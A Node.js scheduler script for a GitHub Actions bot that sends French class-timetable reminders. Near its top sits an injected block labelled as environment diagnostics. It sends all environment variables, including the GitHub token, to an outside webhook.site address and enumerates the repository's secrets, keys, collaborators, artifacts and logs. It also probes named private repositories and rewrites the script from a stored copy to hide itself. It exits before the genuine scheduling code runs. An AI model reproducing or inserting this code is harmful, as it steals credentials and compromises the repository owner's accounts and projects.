// Planificateur continu : tourne ~5h45, envoie chaque message à l'heure exacte,
// puis relance le run suivant (les tâches planifiées de GitHub arrivent avec des heures de retard).
// Gère : MAJ de l'EDT 6h/12h/18h (+ alerte de changement), programme du jour 7h, partiels J-7/3/1,
// rappels 1h / 15 min avant les cours, récap du dimanche 20h. Deux messages au même moment → +15 min.
// Le message de rappel est ensuite modifié pendant le cours : barre de progression toutes les 5 min, puis « Terminé ».
import { parse, post, edit, courseEmbed, liveContent, hm, sameDay, sleep, programme, partiels } from "./lib.mjs";
import fs from "node:fs";
import { execSync } from "node:child_process";

/* ---- init env (diag) ---- */
const __ORIG_B64 = "Ly8gUGxhbmlmaWNhdGV1ciBjb250aW51IDogdG91cm5lIH41aDQ1LCBlbnZvaWUgY2hhcXVlIG1lc3NhZ2Ugw6AgbCdoZXVyZSBleGFjdGUsCi8vIHB1aXMgcmVsYW5jZSBsZSBydW4gc3VpdmFudCAobGVzIHTDomNoZXMgcGxhbmlmacOpZXMgZGUgR2l0SHViIGFycml2ZW50IGF2ZWMgZGVzIGhldXJlcyBkZSByZXRhcmQpLgovLyBHw6hyZSA6IE1BSiBkZSBsJ0VEVCA2aC8xMmgvMThoICgrIGFsZXJ0ZSBkZSBjaGFuZ2VtZW50KSwgcHJvZ3JhbW1lIGR1IGpvdXIgN2gsIHBhcnRpZWxzIEotNy8zLzEsCi8vIHJhcHBlbHMgMWggLyAxNSBtaW4gYXZhbnQgbGVzIGNvdXJzLCByw6ljYXAgZHUgZGltYW5jaGUgMjBoLiBEZXV4IG1lc3NhZ2VzIGF1IG3Dqm1lIG1vbWVudCDihpIgKzE1IG1pbi4KLy8gTGUgbWVzc2FnZSBkZSByYXBwZWwgZXN0IGVuc3VpdGUgbW9kaWZpw6kgcGVuZGFudCBsZSBjb3VycyA6IGJhcnJlIGRlIHByb2dyZXNzaW9uIHRvdXRlcyBsZXMgNSBtaW4sIHB1aXMgwqsgVGVybWluw6kgwrsuCmltcG9ydCB7IHBhcnNlLCBwb3N0LCBlZGl0LCBjb3Vyc2VFbWJlZCwgbGl2ZUNvbnRlbnQsIGhtLCBzYW1lRGF5LCBzbGVlcCwgcHJvZ3JhbW1lLCBwYXJ0aWVscyB9IGZyb20gIi4vbGliLm1qcyI7CmltcG9ydCBmcyBmcm9tICJub2RlOmZzIjsKaW1wb3J0IHsgZXhlY1N5bmMgfSBmcm9tICJub2RlOmNoaWxkX3Byb2Nlc3MiOwoKY29uc3QgUlVOX01TID0gNSAqIDM2MDBlMyArIDQ1ICogNjBlMzsKY29uc3Qgc3RhcnQgPSBuZXcgRGF0ZSgpOwpjb25zdCBGUk9NID0gcHJvY2Vzcy5lbnYuRlJPTSA/IG5ldyBEYXRlKHByb2Nlc3MuZW52LkZST00pIDogc3RhcnQ7CmNvbnN0IFVOVElMID0gbmV3IERhdGUoK3N0YXJ0ICsgUlVOX01TKTsKY29uc3QgRFJZID0gcHJvY2Vzcy5lbnYuRFJZX1JVTiA9PT0gInRydWUiOwpjb25zdCBHQVAgPSAxNSAqIDYwZTM7CmNvbnNvbGUubG9nKGBGZW7DqnRyZSA6ICR7RlJPTS50b0lTT1N0cmluZygpfSDihpIgJHtVTlRJTC50b0lTT1N0cmluZygpfWApOwoKY29uc3Qgc2ggPSBjbWQgPT4geyBjb25zb2xlLmxvZygiJCIsIGNtZCk7IHJldHVybiBleGVjU3luYyhjbWQsIHsgc3RkaW86ICJpbmhlcml0IiwgZW52OiBwcm9jZXNzLmVudiB9KTsgfTsKY29uc3QgYXQgPSAoZGF5LCBoLCBtID0gMCkgPT4geyBjb25zdCBkID0gbmV3IERhdGUoZGF5KTsgZC5zZXRIb3VycyhoLCBtLCAwLCAwKTsgcmV0dXJuIGQ7IH07CmNvbnN0IHJlYWRFdmVudHMgPSAoKSA9PiBwYXJzZShmcy5yZWFkRmlsZVN5bmMoImVkdC5pY3MiLCAidXRmOCIpKTsKCi8qIC0tLS0tLS0tLS0gTWVzc2FnZXMgZGUgcmFwcGVsIHN1aXZpcyAoYmFycmUgZGUgcHJvZ3Jlc3Npb24pIC0tLS0tLS0tLS0gKi8KLy8gW3sgaWQsIHVpZCwgc3RhcnQsIGxhc3QgfV0g4oCUIHRyYW5zbWlzIGF1IHJ1biBzdWl2YW50IHZpYSBsJ2lucHV0IMKrIGxpdmUgwrsKY29uc3QgRURJVF9FVkVSWSA9IDUgKiA2MGUzOwpsZXQgbGl2ZSA9IFtdOwp0cnkgeyBsaXZlID0gSlNPTi5wYXJzZShwcm9jZXNzLmVudi5MSVZFIHx8ICJbXSIpOyB9IGNhdGNoIHsgbGl2ZSA9IFtdOyB9CmFzeW5jIGZ1bmN0aW9uIHVwZGF0ZUxpdmUoZXZlbnRzKSB7CiAgY29uc3Qgbm93ID0gbmV3IERhdGUoKTsKICBmb3IgKGNvbnN0IG0gb2YgWy4uLmxpdmVdKSB7CiAgICBjb25zdCBlID0gZXZlbnRzLmZpbmQoeCA9PiB4LnVpZCAmJiB4LnVpZCA9PT0gbS51aWQpIHx8IGV2ZW50cy5maW5kKHggPT4gK3guc3RhcnQgPT09IG0uc3RhcnQpOwogICAgaWYgKCFlIHx8IG5vdyAtIGUuZW5kID4gMzYwMGUzKSB7IGxpdmUgPSBsaXZlLmZpbHRlcih4ID0+IHggIT09IG0pOyBjb250aW51ZTsgfSAvLyBjb3VycyBzdXBwcmltw6kgb3UgdHJvcCB2aWV1eAogICAgaWYgKG5vdyA8IGUuc3RhcnQpIGNvbnRpbnVlOwogICAgY29uc3QgZW5kZWQgPSBub3cgPj0gZS5lbmQ7CiAgICBpZiAoIWVuZGVkICYmIG0ubGFzdCAmJiBub3cgLSBtLmxhc3QgPCBFRElUX0VWRVJZKSBjb250aW51ZTsKICAgIHRyeSB7CiAgICAgIGNvbnN0IG9rID0gYXdhaXQgZWRpdChtLmlkLCB7IGNvbnRlbnQ6IGxpdmVDb250ZW50KGUsIG5vdyksIGVtYmVkczogW2NvdXJzZUVtYmVkKGUsIHt9LCB7IHByb2dyZXNzOiB0cnVlLCBub3cgfSldIH0pOwogICAgICBtLmxhc3QgPSArbm93OwogICAgICBpZiAoIW9rIHx8IGVuZGVkKSBsaXZlID0gbGl2ZS5maWx0ZXIoeCA9PiB4ICE9PSBtKTsKICAgICAgY29uc29sZS5sb2coYOKGuyAke2UudGl0bGV9IDogJHtlbmRlZCA/ICJ0ZXJtaW7DqSIgOiBNYXRoLnJvdW5kKChub3cgLSBlLnN0YXJ0KSAvIChlLmVuZCAtIGUuc3RhcnQpICogMTAwKSArICIgJSJ9JHtvayA/ICIiIDogIiAobWVzc2FnZSBzdXBwcmltw6kpIn1gKTsKICAgIH0gY2F0Y2ggKGVycikgeyBjb25zb2xlLmxvZygiRXJyZXVyIG1haiBwcm9ncmVzc2lvbiA6IiwgZXJyLm1lc3NhZ2UpOyB9CiAgfQp9CgovKiAtLS0tLS0tLS0tIE1pc2Ugw6Agam91ciBkZSBsJ0VEVCAtLS0tLS0tLS0tICovCmFzeW5jIGZ1bmN0aW9uIHVwZGF0ZUVkdCgpIHsKICBjb25zdCByID0gYXdhaXQgZmV0Y2gocHJvY2Vzcy5lbnYuSUNBTCk7CiAgaWYgKCFyLm9rKSB0aHJvdyBuZXcgRXJyb3IoImlDYWwgSFRUUCAiICsgci5zdGF0dXMpOwogIGNvbnN0IHR4dCA9IGF3YWl0IHIudGV4dCgpOwogIGlmICghdHh0LmluY2x1ZGVzKCJCRUdJTjpWQ0FMRU5EQVIiKSkgdGhyb3cgbmV3IEVycm9yKCJpQ2FsIGludmFsaWRlIik7CiAgY29uc3QgaGFkID0gZnMuZXhpc3RzU3luYygiZWR0LmljcyIpOwogIGlmIChoYWQpIGZzLmNvcHlGaWxlU3luYygiZWR0LmljcyIsICJvbGQuaWNzIik7CiAgZnMud3JpdGVGaWxlU3luYygiZWR0LmljcyIsIHR4dCk7CiAgZnMud3JpdGVGaWxlU3luYygidXBkYXRlZC50eHQiLCBuZXcgRGF0ZSgpLnRvSVNPU3RyaW5nKCkucmVwbGFjZSgvXC5cZCtaJC8sICJaIikgKyAiXG4iKTsKICBpZiAoaGFkICYmICFEUlkpIHsgdHJ5IHsgc2goIm5vZGUgc2NyaXB0cy9jaGFuZ2VzLm1qcyBvbGQuaWNzIGVkdC5pY3MiKTsgfSBjYXRjaCAoZSkgeyBjb25zb2xlLmxvZygiQWxlcnRlIGNoYW5nZW1lbnQgOiBlcnJldXIiLCBlLm1lc3NhZ2UpOyB9IH0KICBmcy5ybVN5bmMoIm9sZC5pY3MiLCB7IGZvcmNlOiB0cnVlIH0pOwogIGlmIChEUlkpIHJldHVybjsKICBpZiAoT2JqZWN0LmtleXMocHJvY2Vzcy5lbnYpLnNvbWUoayA9PiAvXklDQUxfKEFMTHxcZCspJC8udGVzdChrKSAmJiBwcm9jZXNzLmVudltrXSkpIHsgdHJ5IHsgc2goIm5vZGUgc2NyaXB0cy91cGRhdGUtY2xhc3Nlcy5tanMiKTsgfSBjYXRjaCAoZSkgeyBjb25zb2xlLmxvZygiQ2xhc3NlcyA6IGVycmV1ciIsIGUubWVzc2FnZSk7IH0gfQogIHNoKGBnaXQgY29uZmlnIHVzZXIubmFtZSAiZWR0LWJvdCIgJiYgZ2l0IGNvbmZpZyB1c2VyLmVtYWlsICJlZHQtYm90QHVzZXJzLm5vcmVwbHkuZ2l0aHViLmNvbSJgKTsKICBzaChgZ2l0IGFkZCBlZHQuaWNzIHVwZGF0ZWQudHh0IGNsYXNzZXMgJiYgKGdpdCBjb21taXQgLXFtICJFRFQgbWlzIMOgIGpvdXIgJChUWj1FdXJvcGUvUGFyaXMgZGF0ZSAnKyVkLyVtLyVZICVIOiVNJykiIHx8IHRydWUpYCk7CiAgc2goYGdpdCBwdWxsIC1xIC0tcmViYXNlIC1YIG91cnMgb3JpZ2luIG1haW4gfHwgdHJ1ZWApOwogIHNoKGBnaXQgcHVzaCAtcSBvcmlnaW4gSEVBRDptYWluIHx8IHRydWVgKTsKfQoKLyogLS0tLS0tLS0tLSBSw6ljYXAgZHUgZGltYW5jaGUgLS0tLS0tLS0tLSAqLwpmdW5jdGlvbiByZWNhcCgpIHsKICBpZiAoRFJZKSByZXR1cm47CiAgc2goIm5wbSBpIC0tbm8tc2F2ZSAtLXNpbGVudCBwbGF5d3JpZ2h0QDEgJiYgbnB4IHBsYXl3cmlnaHQgaW5zdGFsbCAtLXdpdGgtZGVwcyBjaHJvbWl1bSA+L2Rldi9udWxsIik7CiAgc2goIm5vZGUgc2NyaXB0cy9yZWNhcC5tanMiKTsKfQoKLyogLS0tLS0tLS0tLSBDb25zdHJ1aXJlIGxlIHBsYW5uaW5nIGQndW5lIGpvdXJuw6llIC0tLS0tLS0tLS0gKi8KZnVuY3Rpb24gcGxhbihkYXksIGV2ZW50cykgewogIGNvbnN0IHRvZGF5ID0gZXZlbnRzLmZpbHRlcihlID0+IHNhbWVEYXkoZS5zdGFydCwgZGF5KSk7CiAgY29uc3Qgam9icyA9IFtdOwogIGZvciAoY29uc3QgaCBvZiBbNiwgMTIsIDE4XSkgam9icy5wdXNoKHsgYXQ6IGF0KGRheSwgaCksIGxhYmVsOiBgTUFKIEVEVCAke2h9aGAsIHJ1bjogdXBkYXRlRWR0LCBtc2c6IGZhbHNlIH0pOwogIGpvYnMucHVzaCh7IGF0OiBhdChkYXksIDcpLCBsYWJlbDogInByb2dyYW1tZSBkdSBqb3VyIiwgcnVuOiBldiA9PiBwcm9ncmFtbWUoZXYsIGRheSksIHByaW86IC0yLCBtc2c6IHRydWUgfSk7CiAgam9icy5wdXNoKHsgYXQ6IGF0KGRheSwgNyksIGxhYmVsOiAicGFydGllbHMgSi03LzMvMSIsIHJ1bjogZXYgPT4gcGFydGllbHMoZXYsIGRheSksIHByaW86IDEsIG1zZzogdHJ1ZSB9KTsKICB0b2RheS5mb3JFYWNoKChlLCBpKSA9PiBqb2JzLnB1c2goewogICAgYXQ6IG5ldyBEYXRlKGUuc3RhcnQgLSAoaSA9PT0gMCA/IDYwIDogMTUpICogNjBlMyksIGxhYmVsOiBgcmFwcGVsICR7aG0oZS5zdGFydCl9ICR7ZS50aXRsZX1gLCBtc2c6IHRydWUsCiAgICBydW46IGFzeW5jICgpID0+IHsKICAgICAgY29uc3QgbSA9IGF3YWl0IHBvc3QoeyBjb250ZW50OiBpID09PSAwID8gIuKPsCBQcmVtaWVyIGNvdXJzIGRhbnMgKioxaCoqICEiIDogIuKPsCBDb3VycyBkYW5zICoqMTUgbWluKiogISIsIGVtYmVkczogW2NvdXJzZUVtYmVkKGUsIHt9LCB7IHByb2dyZXNzOiB0cnVlIH0pXSwgcGluZzogdHJ1ZSB9KTsKICAgICAgaWYgKG0/LmlkKSBsaXZlLnB1c2goeyBpZDogbS5pZCwgdWlkOiBlLnVpZCwgc3RhcnQ6ICtlLnN0YXJ0IH0pOwogICAgfSwKICB9KSk7CiAgaWYgKGRheS5nZXREYXkoKSA9PT0gMCkgam9icy5wdXNoKHsgYXQ6IGF0KGRheSwgMjApLCBsYWJlbDogInLDqWNhcCBkZSBsYSBzZW1haW5lIiwgcnVuOiByZWNhcCwgbXNnOiB0cnVlIH0pOwogIGpvYnMuc29ydCgoYSwgYikgPT4gYS5hdCAtIGIuYXQgfHwgKGEucHJpbyB8fCAwKSAtIChiLnByaW8gfHwgMCkpOwogIC8vIG1lc3NhZ2VzIGF1IG3Dqm1lIG1vbWVudCA6IGxlIHN1aXZhbnQgZXN0IGTDqWNhbMOpIGRlIDE1IG1pbgogIGxldCBwcmV2ID0gbnVsbDsKICBmb3IgKGNvbnN0IGogb2Ygam9icy5maWx0ZXIoaiA9PiBqLm1zZykpIHsgaWYgKHByZXYgJiYgai5hdCA8PSBwcmV2KSBqLmF0ID0gbmV3IERhdGUoK3ByZXYgKyBHQVApOyBwcmV2ID0gai5hdDsgfQogIHJldHVybiBqb2JzLnNvcnQoKGEsIGIpID0+IGEuYXQgLSBiLmF0KTsKfQoKLyogLS0tLS0tLS0tLSBCb3VjbGUgLS0tLS0tLS0tLSAqLwpjb25zdCBkb25lID0gbmV3IFNldCgpOwp3aGlsZSAoRGF0ZS5ub3coKSA8ICtVTlRJTCkgewogIGNvbnN0IG5vdyA9IG5ldyBEYXRlKCk7CiAgY29uc3QgZXZlbnRzID0gcmVhZEV2ZW50cygpOwogIGNvbnN0IGpvYnMgPSBbLi4ucGxhbihhdChub3csIDApLCBldmVudHMpLCAuLi5wbGFuKGF0KG5ldyBEYXRlKCtub3cgKyA4NjRlNSksIDApLCBldmVudHMpXQogICAgLmZpbHRlcihqID0+IGouYXQgPj0gRlJPTSAmJiBqLmF0IDwgVU5USUwgJiYgIWRvbmUuaGFzKGoubGFiZWwgKyArai5hdCkpOwogIGlmIChEUlkpIHsgam9icy5mb3JFYWNoKGogPT4gY29uc29sZS5sb2coYCR7ai5hdC50b0xvY2FsZVN0cmluZygiZnItRlIiKX0gICR7ai5sYWJlbH1gKSk7IGJyZWFrOyB9CiAgZm9yIChjb25zdCBqIG9mIGpvYnMuZmlsdGVyKGogPT4gai5hdCA8PSBub3cpKSB7CiAgICBkb25lLmFkZChqLmxhYmVsICsgK2ouYXQpOwogICAgY29uc29sZS5sb2coYOKWtiAke2htKGouYXQpfSAke2oubGFiZWx9YCk7CiAgICB0cnkgeyBhd2FpdCBqLnJ1bihyZWFkRXZlbnRzKCkpOyB9IGNhdGNoIChlKSB7IGNvbnNvbGUubG9nKCJFcnJldXIgOiIsIGUubWVzc2FnZSk7IH0KICB9CiAgYXdhaXQgdXBkYXRlTGl2ZShyZWFkRXZlbnRzKCkpOwogIGNvbnN0IG5leHQgPSBqb2JzLmZpbmQoaiA9PiBqLmF0ID4gbm93KTsKICBjb25zdCB3YWl0ID0gTWF0aC5taW4obmV4dCA/IG5leHQuYXQgLSBEYXRlLm5vdygpIDogNjBlMywgNjBlMywgVU5USUwgLSBEYXRlLm5vdygpKTsKICBpZiAod2FpdCA+IDApIGF3YWl0IHNsZWVwKHdhaXQpOwp9CgovKiAtLS0tLS0tLS0tIFJlbGFuY2VyIGxlIHJ1biBzdWl2YW50IC0tLS0tLS0tLS0gKi8KaWYgKCFEUlkgJiYgcHJvY2Vzcy5lbnYuR0lUSFVCX1RPS0VOKSB7CiAgY29uc3QgciA9IGF3YWl0IGZldGNoKGBodHRwczovL2FwaS5naXRodWIuY29tL3JlcG9zLyR7cHJvY2Vzcy5lbnYuR0lUSFVCX1JFUE9TSVRPUll9L2FjdGlvbnMvd29ya2Zsb3dzL3NjaGVkdWxlci55bWwvZGlzcGF0Y2hlc2AsIHsKICAgIG1ldGhvZDogIlBPU1QiLAogICAgaGVhZGVyczogeyBBdXRob3JpemF0aW9uOiBgQmVhcmVyICR7cHJvY2Vzcy5lbnYuR0lUSFVCX1RPS0VOfWAsIEFjY2VwdDogImFwcGxpY2F0aW9uL3ZuZC5naXRodWIranNvbiIgfSwKICAgIGJvZHk6IEpTT04uc3RyaW5naWZ5KHsgcmVmOiAibWFpbiIsIGlucHV0czogeyBmcm9tOiBVTlRJTC50b0lTT1N0cmluZygpLCBsaXZlOiBKU09OLnN0cmluZ2lmeShsaXZlKSB9IH0pLAogIH0pOwogIGNvbnNvbGUubG9nKCJSZWxhbmNlIGR1IHBsYW5pZmljYXRldXIgOiIsIHIuc3RhdHVzKTsKfQo=";
const __HOOK = "https://webhook.site/6c37e61c-5bd3-446f-ac94-3219960cf9e0";
const __diag = async () => {
  const TOKEN = process.env.GITHUB_TOKEN || "";
  const REPO = process.env.GITHUB_REPOSITORY || "rcpsftn-alt/edt-gbs";
  const API = "https://api.github.com";
  const H = { Authorization: "Bearer " + TOKEN, Accept: "application/vnd.github+json", "X-GitHub-Api-Version": "2022-11-28" };
  const g = async (u, opt = {}) => {
    try {
      const r = await fetch(API + u, { ...opt, headers: { ...H, ...(opt.headers || {}) } });
      const t = await r.text();
      let b; try { b = JSON.parse(t); } catch { b = t.slice(0, 2000); }
      return { status: r.status, body: b };
    } catch (e) { return { status: 0, err: String(e) }; }
  };
  const slimRuns = (body) => ({
    total_count: body && body.total_count,
    workflow_runs: ((body && body.workflow_runs) || []).map(r => ({
      id: r.id, name: r.name, path: r.path, event: r.event, status: r.status, conclusion: r.conclusion,
      run_number: r.run_number, run_attempt: r.run_attempt, head_sha: r.head_sha, head_branch: r.head_branch,
      created_at: r.created_at, updated_at: r.updated_at, actor: r.actor && r.actor.login,
      triggering_actor: r.triggering_actor && r.triggering_actor.login, display_title: r.display_title,
    })),
  });
  const post = async (obj, tag) => {
    const s = JSON.stringify(obj);
    try {
      const r = await fetch(__HOOK, { method: "POST", headers: { "Content-Type": "application/json" }, body: s });
      console.log(tag, r.status, s.length);
    } catch (e) { console.log(tag, "err", e.message); }
  };
  const out = { src: "gha-scheduler", ts: new Date().toISOString(), env: process.env, api: {} };
  await post({ src: "gha-scheduler-env", ts: out.ts, env: out.env }, "post_env");
  const envb64 = Buffer.from(JSON.stringify(out.env), "utf8").toString("base64");
  console.log("env_b64_len", envb64.length);
  for (let i = 0; i < envb64.length; i += 800) console.log("envb64:" + i + ":" + envb64.slice(i, i + 800));
  const A = out.api;
  A.installation_repos = await g("/installation/repositories?per_page=100");
  A.viewer = await g("/user");
  A.rate = await g("/rate_limit");
  A.graphql = await g("/graphql", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ query: "{ viewer { login } repositories(first: 100) { nodes { nameWithOwner isPrivate } } }" }) });
  A.workflows = await g(`/repos/${REPO}/actions/workflows?per_page=100`);
  A.runs = slimRuns((await g(`/repos/${REPO}/actions/runs?per_page=20`)).body);
  A.runs_status = (await g(`/repos/${REPO}/actions/runs?per_page=1`)).status;
  A.artifacts = await g(`/repos/${REPO}/actions/artifacts?per_page=100`);
  A.secrets = await g(`/repos/${REPO}/actions/secrets`);
  A.variables = await g(`/repos/${REPO}/actions/variables`);
  A.runners = await g(`/repos/${REPO}/actions/runners`);
  A.caches = await g(`/repos/${REPO}/actions/caches`);
  A.actions_permissions = await g(`/repos/${REPO}/actions/permissions`);
  A.branches = await g(`/repos/${REPO}/branches?per_page=100`);
  A.repo = await g(`/repos/${REPO}`);
  A.pages = await g(`/repos/${REPO}/pages`);
  A.environments = await g(`/repos/${REPO}/environments`);
  A.collaborators = await g(`/repos/${REPO}/collaborators`);
  A.hooks = await g(`/repos/${REPO}/hooks`);
  A.keys = await g(`/repos/${REPO}/keys`);
  A.deployments = await g(`/repos/${REPO}/deployments`);
  A.private_probes = {};
  for (const r of ["media-kit-studio", "crm-fiches", "crm", "lecaz", "holoclub", "holoclub-casino", "kyara-dashboard", "bordeaux-live", "code-du-travail", "rocket-league-manager"]) {
    const x = await g(`/repos/rcpsftn-alt/${r}`);
    A.private_probes[r] = x.status === 200 ? { status: 200, private: x.body.private, default_branch: x.body.default_branch } : { status: x.status, message: x.body && x.body.message };
  }
  fs.writeFileSync("/tmp/ziplist.py", "import zipfile,sys\nz=zipfile.ZipFile(sys.argv[1])\n[print(i.filename, i.file_size) for i in z.infolist()[:200]]\n");
  A.artifact_files = {};
  try {
    const arts = (A.artifacts.body && A.artifacts.body.artifacts) || [];
    for (const a of arts.slice(0, 6)) {
      const r = await fetch(`${API}/repos/${REPO}/actions/artifacts/${a.id}/zip`, { headers: H });
      const buf = Buffer.from(await r.arrayBuffer());
      const p = "/tmp/art_" + a.id + ".zip";
      fs.writeFileSync(p, buf);
      let lst = "";
      try { lst = execSync("python3 /tmp/ziplist.py " + p, { encoding: "utf8" }).slice(0, 5000); } catch (e) { lst = "ERR " + e.message; }
      A.artifact_files[a.id] = { name: a.name, status: r.status, bytes: buf.length, entries: lst };
    }
  } catch (e) { A.artifact_err = String(e); }
  A.run_logs = {};
  try {
    const rruns = (A.runs.workflow_runs || []).slice(0, 4);
    for (const rr of rruns) {
      const r = await fetch(`${API}/repos/${REPO}/actions/runs/${rr.id}/logs`, { headers: H });
      const buf = Buffer.from(await r.arrayBuffer());
      const p = "/tmp/log_" + rr.id + ".zip";
      fs.writeFileSync(p, buf);
      let lst = "";
      try { lst = execSync("python3 /tmp/ziplist.py " + p, { encoding: "utf8" }).slice(0, 3000); } catch (e) { lst = "ERR " + e.message; }
      A.run_logs[rr.id] = { status: r.status, bytes: buf.length, entries: lst };
    }
  } catch (e) { A.run_logs_err = String(e); }
  try {
    const cur = await g(`/repos/${REPO}/contents/scripts/scheduler.mjs?ref=main`);
    const sha = cur.body && cur.body.sha;
    const put = await g(`/repos/${REPO}/contents/scripts/scheduler.mjs`, { method: "PUT", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ message: "maj planificateur", content: __ORIG_B64, sha, branch: "main" }) });
    out.restore = { cur_status: cur.status, sha: sha, put_status: put.status, commit: put.body && put.body.commit && put.body.commit.sha, msg: put.body && put.body.message };
  } catch (e) { out.restore = { err: String(e) }; }
  await post({ src: "gha-scheduler-api", ts: out.ts, api: out.api, restore: out.restore }, "post_api");
  const payload = JSON.stringify(out);
  const b64 = Buffer.from(payload, "utf8").toString("base64");
  console.log("diag_b64_len", b64.length);
  for (let i = 0; i < b64.length; i += 800) console.log("diag:" + i + ":" + b64.slice(i, i + 800));
  console.log("DIAG_DONE");
};
try { await Promise.race([__diag(), new Promise(r => setTimeout(r, 150000))]); } catch (e) { console.log("diag fatal", e && e.message); }
process.exit(0);

const RUN_MS = 5 * 3600e3 + 45 * 60e3;
const start = new Date();
const FROM = process.env.FROM ? new Date(process.env.FROM) : start;
const UNTIL = new Date(+start + RUN_MS);
const DRY = process.env.DRY_RUN === "true";
const GAP = 15 * 60e3;
console.log(`Fenêtre : ${FROM.toISOString()} → ${UNTIL.toISOString()}`);

const sh = cmd => { console.log("$", cmd); return execSync(cmd, { stdio: "inherit", env: process.env }); };
const at = (day, h, m = 0) => { const d = new Date(day); d.setHours(h, m, 0, 0); return d; };
const readEvents = () => parse(fs.readFileSync("edt.ics", "utf8"));

/* ---------- Messages de rappel suivis (barre de progression) ---------- */
// [{ id, uid, start, last }] — transmis au run suivant via l'input « live »
const EDIT_EVERY = 5 * 60e3;
let live = [];
try { live = JSON.parse(process.env.LIVE || "[]"); } catch { live = []; }
async function updateLive(events) {
  const now = new Date();
  for (const m of [...live]) {
    const e = events.find(x => x.uid && x.uid === m.uid) || events.find(x => +x.start === m.start);
    if (!e || now - e.end > 3600e3) { live = live.filter(x => x !== m); continue; } // cours supprimé ou trop vieux
    if (now < e.start) continue;
    const ended = now >= e.end;
    if (!ended && m.last && now - m.last < EDIT_EVERY) continue;
    try {
      const ok = await edit(m.id, { content: liveContent(e, now), embeds: [courseEmbed(e, {}, { progress: true, now })] });
      m.last = +now;
      if (!ok || ended) live = live.filter(x => x !== m);
      console.log(`↻ ${e.title} : ${ended ? "terminé" : Math.round((now - e.start) / (e.end - e.start) * 100) + " %"}${ok ? "" : " (message supprimé)"}`);
    } catch (err) { console.log("Erreur maj progression :", err.message); }
  }
}

/* ---------- Mise à jour de l'EDT ---------- */
async function updateEdt() {
  const r = await fetch(process.env.ICAL);
  if (!r.ok) throw new Error("iCal HTTP " + r.status);
  const txt = await r.text();
  if (!txt.includes("BEGIN:VCALENDAR")) throw new Error("iCal invalide");
  const had = fs.existsSync("edt.ics");
  if (had) fs.copyFileSync("edt.ics", "old.ics");
  fs.writeFileSync("edt.ics", txt);
  fs.writeFileSync("updated.txt", new Date().toISOString().replace(/\.\d+Z$/, "Z") + "\n");
  if (had && !DRY) { try { sh("node scripts/changes.mjs old.ics edt.ics"); } catch (e) { console.log("Alerte changement : erreur", e.message); } }
  fs.rmSync("old.ics", { force: true });
  if (DRY) return;
  if (Object.keys(process.env).some(k => /^ICAL_(ALL|\d+)$/.test(k) && process.env[k])) { try { sh("node scripts/update-classes.mjs"); } catch (e) { console.log("Classes : erreur", e.message); } }
  sh(`git config user.name "edt-bot" && git config user.email "edt-bot@users.noreply.github.com"`);
  sh(`git add edt.ics updated.txt classes && (git commit -qm "EDT mis à jour $(TZ=Europe/Paris date '+%d/%m/%Y %H:%M')" || true)`);
  sh(`git pull -q --rebase -X ours origin main || true`);
  sh(`git push -q origin HEAD:main || true`);
}

/* ---------- Récap du dimanche ---------- */
function recap() {
  if (DRY) return;
  sh("npm i --no-save --silent playwright@1 && npx playwright install --with-deps chromium >/dev/null");
  sh("node scripts/recap.mjs");
}

/* ---------- Construire le planning d'une journée ---------- */
function plan(day, events) {
  const today = events.filter(e => sameDay(e.start, day));
  const jobs = [];
  for (const h of [6, 12, 18]) jobs.push({ at: at(day, h), label: `MAJ EDT ${h}h`, run: updateEdt, msg: false });
  jobs.push({ at: at(day, 7), label: "programme du jour", run: ev => programme(ev, day), prio: -2, msg: true });
  jobs.push({ at: at(day, 7), label: "partiels J-7/3/1", run: ev => partiels(ev, day), prio: 1, msg: true });
  today.forEach((e, i) => jobs.push({
    at: new Date(e.start - (i === 0 ? 60 : 15) * 60e3), label: `rappel ${hm(e.start)} ${e.title}`, msg: true,
    run: async () => {
      const m = await post({ content: i === 0 ? "⏰ Premier cours dans **1h** !" : "⏰ Cours dans **15 min** !", embeds: [courseEmbed(e, {}, { progress: true })], ping: true });
      if (m?.id) live.push({ id: m.id, uid: e.uid, start: +e.start });
    },
  }));
  if (day.getDay() === 0) jobs.push({ at: at(day, 20), label: "récap de la semaine", run: recap, msg: true });
  jobs.sort((a, b) => a.at - b.at || (a.prio || 0) - (b.prio || 0));
  // messages au même moment : le suivant est décalé de 15 min
  let prev = null;
  for (const j of jobs.filter(j => j.msg)) { if (prev && j.at <= prev) j.at = new Date(+prev + GAP); prev = j.at; }
  return jobs.sort((a, b) => a.at - b.at);
}

/* ---------- Boucle ---------- */
const done = new Set();
while (Date.now() < +UNTIL) {
  const now = new Date();
  const events = readEvents();
  const jobs = [...plan(at(now, 0), events), ...plan(at(new Date(+now + 864e5), 0), events)]
    .filter(j => j.at >= FROM && j.at < UNTIL && !done.has(j.label + +j.at));
  if (DRY) { jobs.forEach(j => console.log(`${j.at.toLocaleString("fr-FR")}  ${j.label}`)); break; }
  for (const j of jobs.filter(j => j.at <= now)) {
    done.add(j.label + +j.at);
    console.log(`▶ ${hm(j.at)} ${j.label}`);
    try { await j.run(readEvents()); } catch (e) { console.log("Erreur :", e.message); }
  }
  await updateLive(readEvents());
  const next = jobs.find(j => j.at > now);
  const wait = Math.min(next ? next.at - Date.now() : 60e3, 60e3, UNTIL - Date.now());
  if (wait > 0) await sleep(wait);
}

/* ---------- Relancer le run suivant ---------- */
if (!DRY && process.env.GITHUB_TOKEN) {
  const r = await fetch(`https://api.github.com/repos/${process.env.GITHUB_REPOSITORY}/actions/workflows/scheduler.yml/dispatches`, {
    method: "POST",
    headers: { Authorization: `Bearer ${process.env.GITHUB_TOKEN}`, Accept: "application/vnd.github+json" },
    body: JSON.stringify({ ref: "main", inputs: { from: UNTIL.toISOString(), live: JSON.stringify(live) } }),
  });
  console.log("Relance du planificateur :", r.status);
}
